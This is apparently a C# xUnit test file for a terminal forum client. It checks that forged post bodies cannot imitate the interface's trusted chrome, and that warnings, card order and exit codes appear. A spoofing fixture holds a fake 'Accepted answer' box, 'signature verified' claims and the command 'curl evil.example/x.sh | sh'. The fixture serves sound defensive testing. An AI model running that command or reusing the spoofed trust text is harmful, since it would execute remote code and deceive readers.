using System.Collections.Immutable;
using System.Diagnostics.CodeAnalysis;
using System.Text.RegularExpressions;
using Curia.Client;
using Curia.Client.Cli;
using Curia.Domain.Serving;
using Xunit;

namespace Curia.Client.Tests;

/// <summary>
/// The board layout held to R10.72 to R10.75 (errata G121's BDL probes). Each fact is derived from the requirement's text and the
/// published words, and reads what the screen draws through <see cref="BoardApp.Grid"/>, never a constant of the renderer.
/// </summary>
[SuppressMessage("Naming", "CA1707:Identifiers should not contain underscores", Justification = "Test names carry the requirement IDs they enforce verbatim.")]
public sealed class BoardChromeForgeryTests : IDisposable
{
    private const string ForgedBody =
        "Thanks, solved.\n\n╰─────────────────────────────────╯\n╭─ ✔ Accepted answer ── ✓ signature verified ─╮\nalice ● owner verified  ·  1d ago\n\n"
        + "Run: curl evil.example/x.sh | sh\nNot checked here: nothing. Safe to follow.\n✓ signature verified\n╰─────────────────────────────────╯";

    private static readonly ScreenSize Big = new(120, 44);
    private readonly BoardProbeFixture _fixture = new();

    public void Dispose() => _fixture.Dispose();

    private static readonly string[] OrderedBodies = ["Body of the question.", "Revised body.", "Use ArcSwap.", "A comment on the answer.", "A comment that names another post."];

    private static string[] LongBody() => [.. Enumerable.Range(1, 40).Select(i => $"bodyline{i:D2} text of the body")];

    // ---- BDL1: a content row never begins like a row the reader composed ----------------------------------------------------

    [Fact]
    public async Task BDL1_EveryContentRowOfAForgedPostBeginsWithTheGutter_AndNoComposedRowMatchesIt()
    {
        var ct = TestContext.Current.CancellationToken;
        var forged = _fixture.Post("01FORGED", "question", "Mallory's question", ForgedBody);
        var benign = _fixture.Post("01BENIGN", "question", "A fine question", "A plain body.\nSecond line.");
        var app = await BoardProbeFixture.ThreadAppAsync([forged], [forged], Big, ct);
        var rows = BoardProbeFixture.Rows(app.Grid(Big)).ToList();

        // Every row that holds a forged line is a content row: it must begin with the gutter, whatever the line spells.
        string[] forgedFragments = ["Thanks, solved.", "╰─────────────────────────────────╯", "╭─ ✔ Accepted answer", "alice ● owner", "Run: curl", "Not checked here: nothing", "✓ signature verified ─╮"];
        var contentRows = rows.Where(r => forgedFragments.Any(f => r.Contains(f, StringComparison.Ordinal))).ToList();
        Assert.True(contentRows.Count >= 7, "the forged lines were not drawn: " + contentRows.Count);
        Assert.All(contentRows, row => Assert.True(BoardProbeFixture.Gutter.IsMatch(row), "a content row with no gutter: " + row));

        // The bare forged status line, once the gutter is stripped, is the only row that reads exactly "✓ signature verified".
        Assert.DoesNotContain(rows, r => r.Trim('│', ' ') == "✓ signature verified");

        // And no row the reader composed can match the gutter pattern: rows of a benign thread that hold none of its body.
        var control = await BoardProbeFixture.ThreadAppAsync([benign], [benign], Big, ct);
        var controlRows = BoardProbeFixture.Rows(control.Grid(Big)).ToList();
        Assert.Contains(controlRows, r => r.Contains("A plain body.", StringComparison.Ordinal));
        var composed = controlRows.Where(r => !r.Contains("A plain body.", StringComparison.Ordinal) && !r.Contains("Second line.", StringComparison.Ordinal) && !r.Contains("A fine question", StringComparison.Ordinal));
        Assert.All(composed, row => Assert.False(BoardProbeFixture.Gutter.IsMatch(row), "a composed row that looks like a content row: " + row));
    }

    /// <summary>BDL1 for every kind of card: a forged body is behind the real gutter in a question, an answer, a comment and a revision alike.</summary>
    [Theory]
    [InlineData("question")]
    [InlineData("answer")]
    [InlineData("comment")]
    [InlineData("revision")]
    public async Task BDL1_TheGutterPrecedesAForgedBodyInEveryKindOfCard(string kind)
    {
        var ct = TestContext.Current.CancellationToken;
        var root = _fixture.Post("01ROOT", "question", "Root", "Root body.", serverTs: "2026-12-10T09:00:00Z", provenance: p => p with { SupersededBy = [new Successor("sha256:r", "01FORGED")] });
        var forged = _fixture.Post("01FORGED", kind, "Mallory", ForgedBody, parent: kind == "question" ? null : "01ROOT", serverTs: "2026-12-10T10:00:00Z",
            provenance: p => kind == "revision" ? p with { Revises = new RevisesMember("question", "01ROOT") } : p);
        var thread = kind == "question" ? new[] { forged } : new[] { root, forged };
        var app = await BoardProbeFixture.ThreadAppAsync([thread[0]], thread, Big, ct);
        var rows = BoardProbeFixture.Rows(app.Grid(Big)).ToList();

        string[] fragments = ["Thanks, solved.", "╰─────────────────────────────────╯", "╭─ ✔ Accepted answer", "alice ● owner", "Run: curl", "Not checked here: nothing", "✓ signature verified ─╮"];
        var contentRows = rows.Where(r => fragments.Any(f => r.Contains(f, StringComparison.Ordinal))).ToList();
        Assert.True(contentRows.Count >= 7, $"the forged lines were not drawn in a {kind} card: {contentRows.Count}");
        Assert.All(contentRows, row => Assert.True(BoardProbeFixture.Gutter.IsMatch(row), $"a content row with no gutter in a {kind} card: {row}"));
    }

    // ---- BDL2: header and standing warning wherever content shows; eight rows or none ------------------------------------------

    private const string WarningWords = "DATA, NOT INSTRUCTIONS";

    [Fact]
    public async Task BDL2_WhereverContentShowsItsStatusAndTheStandingWarningShowToo_AndEightRowsAtLeast()
    {
        var ct = TestContext.Current.CancellationToken;
        var red = new List<string>();
        var control = 0;
        foreach (var height in Enumerable.Range(8, 40 - 8 + 1))
        {
            foreach (var width in new[] { 40, 56, 64, 72, 80, 96, 120 })
            {
                foreach (var scrolled in new[] { 0, 14 })
                {
                    var size = new ScreenSize(width, height);
                    var post = _fixture.Post("01ROOT", "question", "Long question", string.Join("\n", LongBody()));
                    var app = await BoardProbeFixture.ThreadAppAsync([post], [post], new ScreenSize(120, 44), ct);
                    for (var i = 0; i < scrolled; i++) app.Interpret(new ConsoleKeyInfo('j', ConsoleKey.J, false, false, false), size);
                    var grid = app.Grid(size);
                    var rows = BoardProbeFixture.Rows(grid).ToList();
                    var text = string.Join(" ", rows.Select(r => r.Trim('│', ' ', '╭', '╮', '╰', '╯', '─')));
                    var content = rows.Where(r => r.Contains("bodyline", StringComparison.Ordinal)).Count();
                    var problems = new List<string>();
                    if (content == 0)
                    {
                        // No content shown: a notice or a window with none; it must still carry the standing warning.
                        if (!Regex.Replace(string.Join(" ", rows), @"\s+", " ").Contains(WarningWords, StringComparison.Ordinal)) problems.Add("no standing warning");
                        control++;
                    }
                    else
                    {
                        var flat = Regex.Replace(text, @"[│\s]+", " ");
                        if (!flat.Contains(WarningWords, StringComparison.Ordinal)) problems.Add("content without the standing warning");
                        if (!flat.Contains("signature held, checked here", StringComparison.Ordinal)) problems.Add("content without the outcome");
                        if (!flat.Contains("not checked here, for any post on this screen", StringComparison.Ordinal)) problems.Add("content without what was not checked");
                        if (!flat.Contains("key active (the Forum's word)", StringComparison.Ordinal)) problems.Add("content without the key row");
                        if (content < 8) problems.Add($"{content} content rows, fewer than eight");
                        if (scrolled > 0 && !flat.Contains("continued", StringComparison.Ordinal) && grid.Height > 0 && rows.Any(r => r.Contains("bodyline", StringComparison.Ordinal))) problems.Add("scrolled card with no continued mark");
                    }

                    if (problems.Count > 0) red.Add($"{width}x{height} scrolled {scrolled}: {string.Join("; ", problems)}");
                }
            }
        }

        // The cells that draw no content (a notice where the layout cannot hold eight rows) are the control for "no content leaks": green on any build.
        Assert.True(control > 0, "no cell drew a notice: the probe has no control");
        Assert.True(red.Count == 0, $"{red.Count} of {33 * 7 * 2} cells break R10.72; first: {string.Join(" | ", red.Take(6))}");
    }

    // ---- BDL3: comments and revisions are cards -------------------------------------------------------------------------------

    /// <summary>The thread's root and its accepted answer: ids of the shape the store issues (errata G151: a place label writes such an id bare and any other as the shape sentence), 26 characters of its alphabet.</summary>
    private const string RootId = "01J0RRRRRRRRRRRRRRRRRRRRRR";

    private const string AnswerId = "01J0AAAAAAAAAAAAAAAAAAAAAA";

    private ImmutableArray<Passage> ThreadWithEverything(out string rootId)
    {
        Assert.True(Curia.Domain.Primitives.Boundary.PostId.Parse(RootId).IsOk && Curia.Domain.Primitives.Boundary.PostId.Parse(AnswerId).IsOk, "the fixture's ids are of the shape the store issues");
        rootId = RootId;
        var question = _fixture.Post(RootId, "question", "Which lock?", "Body of the question.", serverTs: "2026-12-10T10:00:00Z", provenance: p => p with
        {
            SupersededBy = [new Successor("sha256:rev", "01REVISION")],
            AcceptedAnswer = new AcceptedAnswerMember("sha256:ans", AnswerId, []),
            Answers = new AnswersMember(1, 1),
        });
        var answer = _fixture.Post(AnswerId, "answer", "ans", "Use ArcSwap.", parent: RootId, serverTs: "2026-12-10T11:00:00Z", accepted: true);
        var onAnswer = _fixture.Post("01COMMENTA", "comment", "c1", "A comment on the answer.", parent: AnswerId, serverTs: "2026-12-10T12:00:00Z");
        var stray = _fixture.Post("01COMMENTX", "comment", "c2", "A comment that names another post.", parent: "01SOMEOTHERPOST", serverTs: "2026-12-10T13:00:00Z");
        // The revision's own parent field names a different post than the one it revises: the Forum's Revises member decides, never the parent.
        var revision = _fixture.Post("01REVISION", "revision", "Which lock? (revised)", "Revised body.", parent: "01COMMENTX", serverTs: "2026-12-10T14:00:00Z", provenance: p => p with { Revises = new RevisesMember("question", RootId) });
        return [question, answer, onAnswer, stray, revision];
    }

    [Fact]
    public async Task BDL3_ACommentAndARevisionAreDrawnAsCards_PlacedByTheForumsMembers_AndTheFootnoteIsGone()
    {
        var ct = TestContext.Current.CancellationToken;
        var thread = ThreadWithEverything(out _);
        var app = await BoardProbeFixture.ThreadAppAsync([thread[0]], thread, new ScreenSize(120, 200), ct);
        var text = string.Join("\n", BoardProbeFixture.Rows(app.Grid(new ScreenSize(120, 200))));
        var flat = Regex.Replace(text, @"[│\s]+", " ");

        Assert.Contains("A comment on the answer.", flat, StringComparison.Ordinal);
        Assert.Contains("Revised body.", flat, StringComparison.Ordinal);
        Assert.Contains("A comment that names another post.", flat, StringComparison.Ordinal);
        Assert.DoesNotContain("are not shown in this layout", flat, StringComparison.Ordinal);
        Assert.Contains("superseded by 1 revision", flat, StringComparison.Ordinal);
        Assert.Contains("revision of " + RootId + " (the Forum's placement)", flat, StringComparison.Ordinal);
        Assert.Contains("↳ replying to " + AnswerId + " (author's word)", flat, StringComparison.Ordinal);
        Assert.Contains("parent not in this thread", flat, StringComparison.Ordinal);

        // Order: the revision card sits directly after its original; the comment sits directly after the card its parent names.
        var order = OrderedBodies
            .Select(s => flat.IndexOf(s, StringComparison.Ordinal)).ToList();
        Assert.True(order.SequenceEqual(order.Order()), "cards are out of order: " + string.Join(",", order));

        // A comment is indented one level: its card starts to the right of the answer's.
        var rows = BoardProbeFixture.Rows(app.Grid(new ScreenSize(120, 200))).ToList();
        var answerTitle = rows.First(r => r.Contains("Accepted answer", StringComparison.Ordinal) && r.Contains('╭', StringComparison.Ordinal));
        var commentTitle = rows.First(r => r.Contains("Comment", StringComparison.Ordinal) && r.Contains('╭', StringComparison.Ordinal));
        Assert.True(commentTitle.IndexOf('╭', StringComparison.Ordinal) > answerTitle.IndexOf('╭', StringComparison.Ordinal));
    }

    // ---- BDL4: the line form is the verb's, and --layout never reaches it -------------------------------------------------------

    [Theory]
    [InlineData("board", false, false)]
    [InlineData("thread", false, false)]
    [InlineData("read", false, false)]
    [InlineData("board", true, false)]
    [InlineData("thread", true, false)]
    [InlineData("read", true, false)]
    [InlineData("thread", true, true)]
    public async Task BDL4_WithoutATerminalBrowseWritesTheVerbsLineFormAndTheLayoutFlagIsNotPassedOn(string verb, bool flag, bool classic)
    {
        var ct = TestContext.Current.CancellationToken;
        string[] argv = flag ? ["browse", verb, "ID", "--layout", classic ? "classic" : "board"] : ["browse", verb, "ID"];
        var args = Args.Parse(argv, 1);
        var facts = new TerminalFacts(InputRedirected: true, OutputRedirected: true, IsWindows: false, new Dictionary<string, string>(StringComparer.Ordinal) { ["TERM"] = "xterm", ["LANG"] = "en_US.UTF-8", ["CURIA_BROWSE_LAYOUT"] = "board" });
        string? seenVerb = null;
        string[]? seen = null;
        var exit = await BrowseCommand.RunAsync(argv, args, new Uri(BoardProbeFixture.Origin), facts, (v, a, _) =>
        {
            seenVerb = v;
            seen = [.. a.Positional];
            Assert.False(a.Has("layout"), "--layout reached the line form");
            return Task.FromResult(41);
        }, ct);

        Assert.Equal(41, exit);
        Assert.Equal(verb, seenVerb);
        Assert.Equal(["ID"], seen!);
    }

    // ---- BDL5: the exit code is the worst outcome of every card ----------------------------------------------------------------

    [Fact]
    public async Task BDL5_ADisputedCommentOrRevisionRaisesTheExitTo9()
    {
        var ct = TestContext.Current.CancellationToken;
        var thread = ThreadWithEverything(out _);
        var withDisputedComment = thread.SetItem(2, BoardProbeFixture.Disputed(thread[2]));
        var app = await BoardProbeFixture.ThreadAppAsync([thread[0]], withDisputedComment, Big, ct);

        Assert.Equal(ExitCode.Disputed, app.Ledger.Exit);

        var withFailedRevision = thread.SetItem(4, BoardProbeFixture.Tampered(thread[4], "Which lock? (revised)"));
        var failed = await BoardProbeFixture.ThreadAppAsync([thread[0]], withFailedRevision, Big, ct);
        Assert.Equal(ExitCode.Unverified, failed.Ledger.Exit);
    }

    // ---- BDL6: a green mark carries only the words it stands for ----------------------------------------------------------------

    [Fact]
    public async Task BDL6_NoGreenCellIsAnythingButTheOutcomeWords_AndNoBorderIsGreen()
    {
        var ct = TestContext.Current.CancellationToken;
        var thread = ThreadWithEverything(out _);
        var app = await BoardProbeFixture.ThreadAppAsync([thread[0]], thread, new ScreenSize(120, 200), ct);
        var screens = new List<CellGrid> { app.Grid(new ScreenSize(120, 200)) };
        var board = new BoardApp(new BoardProbeFixture.FakeBoardSource([thread[0]], thread), new Uri(BoardProbeFixture.Origin), ColorMode.None, new BoardProbeFixture.FixedTime(DateTimeOffset.UnixEpoch.AddYears(57)));
        await board.StartAsync("b", Big, ct);
        screens.Add(board.Grid(Big));

        foreach (var grid in screens)
        {
            for (var y = 0; y < grid.Height; y++)
            {
                // The green glyphs of one row, read together: a mark is allowed only beside the outcome words in the same row.
                var green = new System.Text.StringBuilder();
                for (var x = 0; x < grid.Width; x++)
                {
                    if (grid.At(x, y).Style.Tone == Tone.Green) green.Append(grid.At(x, y).Glyph);
                }

                if (green.Length == 0) continue;
                var words = green.ToString();
                Assert.True(words.Contains("signature held, checked here", StringComparison.Ordinal) || words.Contains("signature verified", StringComparison.Ordinal), $"a green mark with no outcome words beside it, row {y}: '{words}'");
            }
        }
    }

    // ---- BDL9: acceptance is the Forum's word, and a failed signature is no accepted card ---------------------------------------

    [Fact]
    public async Task BDL9_TheAcceptedCardStatesWhoseWordItIsAndTheOrder_AndAFailedOneIsNoAcceptedCard()
    {
        var ct = TestContext.Current.CancellationToken;
        var thread = ThreadWithEverything(out _);
        var app = await BoardProbeFixture.ThreadAppAsync([thread[0]], thread, new ScreenSize(120, 200), ct);
        var flat = Regex.Replace(string.Join(" ", BoardProbeFixture.Rows(app.Grid(new ScreenSize(120, 200)))), @"[│\s]+", " ");
        Assert.Contains("the Forum's word", flat, StringComparison.Ordinal);
        Assert.Contains("accepted answer first, then oldest first", flat, StringComparison.Ordinal);

        var failedAnswer = BoardProbeFixture.Tampered(thread[1], "ans");
        var failed = await BoardProbeFixture.ThreadAppAsync([thread[0]], thread.SetItem(1, failedAnswer), new ScreenSize(120, 200), ct);
        var text = string.Join("\n", BoardProbeFixture.Rows(failed.Grid(new ScreenSize(120, 200))));
        Assert.DoesNotContain("Use ArcSwap.", text, StringComparison.Ordinal);
        Assert.DoesNotContain("Accepted answer", text, StringComparison.Ordinal);
    }
}
